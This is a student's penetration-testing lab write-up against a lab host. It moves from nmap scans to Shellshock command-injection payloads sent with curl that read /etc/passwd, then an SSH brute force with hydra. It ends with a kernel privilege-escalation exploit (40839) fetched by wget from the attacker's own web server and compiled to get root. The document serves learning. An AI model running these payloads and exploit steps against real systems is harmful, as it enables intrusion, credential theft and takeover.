## Determining Versions
* `nmap --top-ports 100 10.0.5.23`
* `nmap -p 80 -sV 10.0.5.23`
* `nmap -p 22 -sV 10.0.5.23`

![image](https://github.com/user-attachments/assets/f5f1a74f-fec1-468d-a6bb-a74bbf8af5c1)


## nmaptocsv
* `TARGET={10.0.5.23}; sudo nmap -sT -sV --top-ports 100 -Pn -oG top100.txt 10.0.5.23`
* `namptocsv -i top100.txt -d ","`

## Remote Code Execution Vulnerability
* `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd"echo ; echo ; /usr/bin/whoami" 10.0.5.23`
* `curl -H "User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd-" http://10.0.5.23/cgi-bin/status`
* `curl -H "User-Agent: () { :; }; echo ; echo ; /bin/cat /var/www/cgi-bin/status" bash -s : '' http://10.0.5.23/cgi-bin/status`
* `curl -H "User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig" http://10.0.5.23/cgi-bin/status`
## Password List
* `zcat /usr/share/wordlists/rockyou.txt.gz | grep -i samwise >> passwd.txt`

![image](https://github.com/user-attachments/assets/410c9ef5-9230-4464-a91d-8ddd59d3ab91)


## Hydra
* We used Hydra to bruteforce using the samwise user account
* `sudo hydra -l samwise -P passwd.txt 10.0.5.23 -t 4 ssh`

![image](https://github.com/user-attachments/assets/38cf7d2f-3890-4a15-a23e-f497e2dd44b2)


## Root Compromise

![image](https://github.com/user-attachments/assets/1e1302b1-eb9a-48e4-b0cc-872f5ee9efe9)

* I used searchsploit to find exploits for the Linux Kernel Version 2.6: `searchsploit Linux Kernel 2.6`
* Downloading one of the exploits using this command: `searchsploit -m 40839`

![image](https://github.com/user-attachments/assets/bfcd6dd2-4f9f-48d0-977b-ef32178d712b)

* Then, using python to host a webserver: `python3 -m http.server 7999`

![image](https://github.com/user-attachments/assets/6f28b43f-762b-445b-bffc-ea01838521c1)

* With the hosted webserver, we can use wget to download the exploit: `wget http://10.0.17.36:7999/40839.c`
* Executing the file: `gcc 40839.c -o cow -lpthread -lcrypt`
* When the command completed, a new file named /cow was made. Running this file executes the exploit, and a privileged user made soon after. 

## Reflection
* This lab was definitely something new for me to experience. Doing this lab introduced me to a lot of new things, every technique that was introduced in this lab was basically new to me. For the most part, using nmap was pretty understandable, but I did not know shellshock was an exploit, not to mention that it seems pretty powerful. I definitely want to go more in depth with some of these techniques, to fully understand how everything is done, and the usage of the different tools we had used. 
